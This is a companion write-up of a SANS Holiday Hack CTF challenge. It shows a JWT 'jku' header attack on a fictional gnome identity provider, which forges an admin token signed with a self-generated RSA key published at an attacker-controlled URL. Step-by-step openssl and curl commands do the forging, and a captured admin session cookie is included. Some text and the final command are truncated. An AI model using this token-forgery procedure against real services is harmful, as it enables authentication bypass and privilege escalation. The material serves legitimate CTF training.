# IdentityProvider

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-3F0992030F7D065D`
> Repository: silly-lily/CTF-Writeups
> Original path: 2025_SANS_Holiday_Hack/Act2/IdentityProvider/README.md
> Source: https://github.com/silly-lily/CTF-Writeups/blob/052e8f003ca8db06134b81e7b776fc086280b930/2025_SANS_Holiday_Hack/Act2/IdentityProvider/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `jwt`
**Platform:** 2025 SANS Holiday Hack
**Difficulty:** 

## Description

Hike over to Paul in the park for a gnomey authentication puzzle adventure. What malicious firmware image are the gnomes downloading? Difficulty: 2 Paul Beckett* Hey, I’m Paul! I’ve been at Counter Hack since 2024 and loving every minute of it. I’m a pentester who digs into web, API, and mobile apps, and I’m also a fan of Linux. When I’m not hacking away, you can catch me enjoying board games, hiking, or paddle boarding! As a pentester, I proper love a good privilege escalation challenge, and that's exactly what we've got here. I've got access to a Gnome's Diagnostic Interface at gnome-48371.atnascorp with the creds gnome:SittingOnAShelf, but it's just a low-privilege account. The gnomes are

## Concept

Reproduce the documented solution for IdentityProvider and recover the flag.

## Objective

Reproduce the documented solution for IdentityProvider and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 0/1 snippets parsed; none executed.

## Indicators

- Rogue Gnome Identity Provider
- Read Paul's Notes
- Access the diagnostic interface
- Answer

## Tools

curl, file, openssl, cyberchef

## Phases

### analysis: Rogue Gnome Identity Provider

Hike over to Paul in the park for a gnomey authentication puzzle adventure. What malicious firmware image are the gnomes downloading? Difficulty: 2 Paul Beckett* Hey, I’m Paul! I’ve been at Counter Hack since 2024 and loving every minute of it. I’m a pentester who digs into web, API, and mobile apps, and I’m also a fan of Linux. When I’m not hacking away, you can catch me enjoying board games, hiking, or paddle boarding! As a pentester, I proper love a good privilege escalation challenge, and th

Documented artifact:
Hi, Paul here. Welcome to my web-server. I've been using it for JWT analysis.

I've discovered the Gnomes have a diagnostic interface that authenticates to an Atnas identity provider.

Unfortunately the gnome:SittingOnAShelf credentials discovered in 2015 don't have sufficient access to view the gnome diagnostic interface.

I've kept some notes in ~/notes

Can you help me gain access to the Gnome diagnostic interface and discover the name of the file the Gnome downloaded? When you identify the filename, enter it in the badge.

### analysis: Read Paul's Notes

Paul's notes detail an attacker-controlled jku JWT vulnerability. The application trusts the JWT's jku header and retrieves the verification key from that URL, allowing paul who who controls the URL paulweb.neighborhood to provide his own public key mykey.json and sign a forged token. Lastly, he creates an authenticated admin session.

```bash
paul@paulweb:~$ ls
notes  www  www-logs
paul@paulweb:~$ cat notes
# Sites

## Captured Gnome:
curl http://gnome-48371.atnascorp/

## ATNAS Identity Provider (IdP):
curl http://idp.atnascorp/

## My CyberChef website:
curl http://paulweb.neighborhood/
### My CyberChef site html files:
~/www/

# Credentials

## Gnome credentials (found on a post-it):
Gnome:SittingOnAShelf

# Curl Commands Used in Analysis of Gnome:

## Gnome Diagnostic Interface authentication required page:
curl http://gnome-48371.atnascorp

## Request IDP Login Page
curl http://idp.atnascorp/?return_uri=http%3A%2F%2Fgnome-48371.atnascorp%2Fauth

## Authenticate to IDP
curl -X POST --data-binary $'username=gnome&password=<REDACTED_SECRET>' http://idp.atnascorp/login

## Pass Auth Token to Gnome
curl -v http://gnome-48371.atnascorp/auth?token=

## Access Gnome Diagnostic Interface
curl -H 'Cookie: session=' http://gnome-48371.atnascorp/diagnostic-interface

## Analyze the JWT
jwt_tool.py 

token=<REDACTED_SECRET>

openssl genpkey -algorithm RSA -out private.pem -pkeyopt rsa_keygen_bits:2048
openssl rsa -pubout -in private.pem -out public.pem

openssl rsa -in private.pem -noout -modulus \
  | cut -d'=' -f2 \
  | xxd -r -p \
  | openssl base64 -A \
  | tr '+/' '-_' \
  | tr -d '=' > n.b64

openssl rsa -pubin -in public.pem -text -noout \
  | grep 'Exponent:' \
  | awk '{print $2}' \
  | tr -d '()' > exponent.txt

printf '%06x' $(cat exponent.txt) > e.hex

xxd -r -p e.hex > e.bin

openssl base64 -A -in e.bin | tr '+/' '-_' | tr -d '=' > e.b64

N=$(cat n.b64)
E=$(cat e.b64)

cat  mykey.json
{
  "keys": [
    {
      "kty": "RSA",
      "use": "sig",
      "alg": "RS256",
      "n": "$N",
      "e": "$E",
      "kid": "mykey"
    }
  ]
}
EOF

cp mykey.json www

echo -n '{"alg":"RS256","jku":"http://paulweb.neighborhood/mykey.json","kid":"mykey","typ": "JWT"}' \
  | openssl base64 -A \
  | tr '+/' '-_' \
  | tr -d '=' > header.b64

echo -n '{"sub":"gnome", "iat": 1763840601,"exp": 1795386000,"iss": "http://idp.atnascorp/","admin":true}' \
  | openssl base64 -A \
  | tr '+/' '-_' \
  | tr -d '=' > payload.b64

DATA="$(cat header.b64).$(cat payload.b64)"

printf '%s' "$DATA" \
  | openssl dgst -sha256 -sign private.pem \
  | openssl base64 -A \
  | tr '+/' '-_' \
  | tr -d '=' \
sig.b64

echo "$DATA.$(cat sig.
```

### analysis: Access the diagnostic interface

Since Paul has already created an authenticated admin session, we can use the session cookie eyJhZG1pbiI6dHJ1ZSwidXNlcm5hbWUiOiJnbm9tZSJ9.aSIvcQ.hcc_DLOJnQoAVG_SRWjcr2Car-g to connect to his session and access the diagnostic interface:

Documented artifact:
paul@paulweb:~$ curl -H 'Cookie: session=eyJhZG1pbiI6dHJ1ZSwidXNlcm5hbWUiOiJnbm9tZSJ9.aSIvcQ.hcc_DLOJnQoAVG_SRWjcr2Car-g' http://gnome-48371.atnascorp/diagnostic-interface

    AtnasCorp : Gnome Diagnostic Interface
    

AtnasCorp : Gnome Diagnostic Interface

System Log
2025-11-22 16:33:32: Movement detected.
2025-11-22 20:44:00: AtnasCorp C&C connection restored.
2025-11-22 21:47:12: Checking for updates.
2025-11-22 21:47:12: Firmware Update available: refrigeration-botnet.bin
2025-11-22 21:47:14: Firmware update downloaded.
2025-11-22 21:47:14: Gnome will reboot to apply firmware update in one hour.

    <div class="s

### analysis: Answer

refrigeration-botnet.bin Looking at the System Log we find name of the firmware that was downloaded: Paul Beckett* Brilliant work on that privilege escalation! You've successfully gained admin access to the diagnostic interface. Now we finally know what updates the gnomes have been receiving - proper good pentesting skills in action!

Documented artifact:
2025-11-22 21:47:12: Firmware Update available: refrigeration-botnet.bin
2025-11-22 21:47:14: Firmware update downloaded.

## Source

- Repository: `silly-lily/CTF-Writeups`
- Path: `2025_SANS_Holiday_Hack/Act2/IdentityProvider/README.md`
- Commit: `052e8f003ca8db06134b81e7b776fc086280b930`
- URL: https://github.com/silly-lily/CTF-Writeups/blob/052e8f003ca8db06134b81e7b776fc086280b930/2025_SANS_Holiday_Hack/Act2/IdentityProvider/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
